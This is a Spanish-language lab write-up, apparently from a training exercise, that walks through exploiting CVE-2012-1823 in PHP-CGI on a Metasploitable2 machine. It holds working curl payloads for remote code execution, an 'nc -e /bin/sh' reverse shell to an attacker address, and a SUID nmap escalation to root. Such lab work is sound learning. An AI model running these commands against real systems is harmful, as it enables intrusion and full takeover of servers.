# Atacando CVE-2012-1823

En, como no, php
https://nvd.nist.gov/vuln/detail/cve-2012-1823
https://cwe.mitre.org/data/definitions/77.html

Lo primero, en el scan inicial con nmap ya habiamos visto:

```
80/tcp    open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
|_http-title: Metasploitable2 - Linux
|_http-server-header: Apache/2.2.8 (Ubuntu) DAV/2
```

apache suele tener vulnerabilidades.  Veamos la version de php:

```
curl -s http://172.28.5.20/phpinfo.php | grep -i "PHP Version"
<a href="http://www.php.net/"><img border="0" src="/phpinfo.php?=PHPE9568F34-D428-11d2-A769-00AA001ACF42" alt="PHP Logo" /></a><h1 class="p">PHP Version 5.2.4-2ubuntu5.10</h1>
```

como no php con mas agujeros que un coladero.
Escogemos una que depende del wrong input validation.
Mediante:
```
curl -s "http://172.28.5.20/index.php?-s"
```
comprobamos que el servidor está en la configuracion vulnerable (cgi)
Pues ya sabemos que es vulnerable.
Que pasa exactamente: esta versión de php, si la query string no lleva =, la trata de forma distinta, pasandola directamente a php-cgi. Este binario no distingue entre argumentos de la url y argumentos para el interprete, asi que se traga todos. Con el argumento -d mofificamos las directivas añadiendo auto_prepend_file y allow_url_include. Y php ya ejecuta codigo que le pasemos por la url. Por ejemplo:
```
curl -s "http://172.28.5.20/index.php?-d+allow_url_include%3don+-d+auto_prepend_file%3dphp://input" --data '<?php system("id; whoami; hostname"); ?>'
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
metasploitable
```

Usando esto, montamos una reverse shell a un puerto cualquiera de nuestra maquina atacante. En un principio intentamos hacerlo abriendo una conexion tcp y redirigiendo la salida a stdin, pero la maquina no tiene el paquete necesario. 
Sin embargo si que tiene nc, así que usando eso:
```
curl -s "http://172.28.5.20/index.php?-d+allow_url_include%3don+-d+auto_prepend_file%3dphp://input" --data-binary '<?php system("nc -e /bin/sh 172.28.5.10 4444 &"); ?>'
```
Y en otra terminal en el atacante:
```
nc -lvnp 4444
Listening on 0.0.0.0 4444
whoami
whoami
whoami
Connection received on 172.28.5.20 55432
www-data
www-data
www-data
```
## Escalado de privilegios
Vamos a intentar obtener root. Para ello primero realizamos una exploración para ver a que tenemos acceso. Vemos que está instalado nmap.
```
find / -perm -4000 -type f 2>/dev/null
# aparece nmap
/usr/bin/nmap --version
Nmap version 4.53 ( http://insecure.org )
ls -la /usr/bin/nmap
-rwsr-xr-x 1 root root 780676 Apr  8  2008 /usr/bin/nmap
```

Eah, nmap nos va a dar root. Haciendo:
```
nmap --interactive

Starting Nmap V. 4.53 ( http://insecure.org )
Welcome to Interactive Mode -- press h <enter> for help
nmap> !sh
id
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
whoami
root
```

esto es dado que nmap tiene el bit SUID a root, lo cual hace que su consola interactiva (esto existia en versiones antiguas) sea root.
